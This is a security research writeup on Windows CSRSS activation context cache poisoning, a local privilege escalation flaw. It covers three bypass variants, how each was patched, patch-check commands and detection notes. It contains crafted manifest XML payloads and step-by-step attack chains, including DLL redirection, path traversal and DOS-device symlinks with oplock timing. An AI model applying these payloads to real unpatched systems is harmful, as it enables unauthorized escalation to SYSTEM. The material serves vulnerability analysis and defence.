# Windows CSRSS Activation Context Cache Poisoning

CSRSS.EXE caches activation contexts (SxS DLL version resolution) session-wide. Low-priv (medium-integrity) process can supply manifest XML causing CSRSS to cache malicious activation context → affects higher-privileged processes in same session → load attacker-controlled DLLs.

Root cause: CSRSS serves as trusted intermediary for activation context creation; accepts client-supplied manifest content w/o adequate privilege segregation.

## Indicators

- Windows missing patches from late 2022 or earlier
- Ability to create files anywhere on filesystem
- Code execution as medium-integrity process in session 1
- Target privileged process runs in same session (SYSTEM services or UAC-elevated processes)

---

## Variant 1: loadFrom Attribute Redirect

Craft manifest for privileged executable using undocumented `loadFrom` attribute → redirects named DLL to attacker-controlled path → submit to CSRSS → cached → privileged process loads attacker's DLL.

```xml
<assembly xmlns="urn:schemas-microsoft-com:asm.v1" manifestVersion="1.0">
  <assemblyIdentity name="SomePrivilegedExecutable" processorArchitecture="amd64"
    version="1.0.0.0" type="win32"/>
  <file loadFrom="c:\attacker\payload.dll" name="advapi32.dll"/>
</assembly>
```

Patch: `sxs.dll!CDllRedir::ContributorCallback` marks `loadFrom`-based contexts non-cacheable.

---

## Variant 2: dependentAssembly Directory Traversal

Bypass `loadFrom` fix via `<dependentAssembly>` w/ traversal sequences in assembly identity name → CSRSS probes WinSxS dir → traversal → reads manifest from attacker-controlled path → caches DLL redirections.

```xml
<assembly xmlns="urn:schemas-microsoft-com:asm.v1" manifestVersion="1.0">
  <assemblyIdentity name="SomePrivilegedExecutable" processorArchitecture="amd64"
    version="1.0.0.0" type="win32"/>
  <dependency cmiv2:discoverable="no">
    <dependentAssembly>
      <assemblyIdentity name="..\..\..\..\..\..\pwn\pwn" version="1.0.0.0"
        processorArchitecture="amd64" language="*"
        publicKeyToken="6595b64144ccf1df" type="win32"/>
    </dependentAssembly>
  </dependency>
</assembly>
```

CSRSS resolves `C:\pwn\pwn.MANIFEST` from attacker path.

Patch: checks for forward/backslashes in `dependentAssembly` names → sets non-cacheable flag.

---

## Variant 3: DOS Device Redirection via Impersonation

CSRSS performs filesystem accesses while impersonating calling process. User creates per-logon-session DOS device symlink (`\??\C:` → `\GLOBAL??\C:\evil`) redirecting `C:` drive for attacker's session. While CSRSS impersonates attacker's token to probe WinSxS manifests → reads from attacker-controlled paths → caches poisoned context.

```
Attack steps:
1. Write fake WinSxS manifest to C:\ActCtX\Windows\WinSxS\<target-assembly>\
2. Create per-session DOS device symlink: \??\C: -> \GLOBAL??\C:\ActCtX\
3. Trigger CSRSS activation context creation for privileged executable
4. CSRSS impersonates caller, probes C:\Windows\WinSxS\,
   actually reads C:\ActCtX\Windows\WinSxS\ due to redirection
5. Oplock on manifest file times the redirection removal/restore around NtQueryInformationFile
   to anchor cache entry to real file ID (bypasses cache entry tying mitigation)
6. Result: poisoned context cached, served to privileged process
```

Bypass initial fix (impersonation during `NtQueryInformationFile`): use oplock for precise timing — remove DOS device redirection during `NtQueryInformationFile` so file ID resolves to legitimate file, restore immediately after → cache entry tied to real file ID but contains malicious manifest.

Final fix: `sxssrv.dll` passes `OBJ_IGNORE_IMPERSONATED_DEVICEMAP` flag to all manifest probing ops → DOS device redirections don't affect manifest resolution regardless of impersonation state.

---

## Validation

```powershell
(Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion").CurrentBuildNumber
Get-HotFix | Where-Object {$_.HotFixID -match "KB5017308|KB5017328|KB5020435"}
(Get-Item "C:\Windows\System32\sxssrv.dll").LastWriteTime  # Patched = newer than late 2022
```

**Post-patch residual surfaces (require prior System-integrity exec):**
- `Dnscache` service: NETWORK SERVICE w/ System integrity in session 0 → compromise enables cache poisoning against SYSTEM services
- `dwm.exe`: interactive user w/ System integrity in interactive session → enables poisoning against SYSTEM processes

```powershell
# Detect Variant 3 setup: unusual DOS device object creation
Get-WmiObject -Query "SELECT * FROM __InstanceCreationEvent WITHIN 1 WHERE TargetInstance ISA 'Win32_Process'"
# Alert on new files in C:\Windows\WinSxS\ from non-system processes
```

---

## Key Takeaways

- CSRSS session-wide activation context cache = privilege escalation primitive: any client-controlled manifest content that gets cached affects all session processes including SYSTEM-level
- Three distinct bypass chains as each fix was introduced: `loadFrom` → directory traversal → DOS device redirection → oplock timing bypass; demonstrates value of root-cause analysis
- DOS device symlinks affect all filesystem accesses made under associated logon session identity, including impersonating code in privileged system processes
- Oplocks provide precise timing control for race bypasses; mitigation relying on file identity anchoring w/o atomic ID+content checks = splittable across oplock callback boundary
- Fully patched Windows (late 2022+) protected via `OBJ_IGNORE_IMPERSONATED_DEVICEMAP` + integrity-level cache segregation
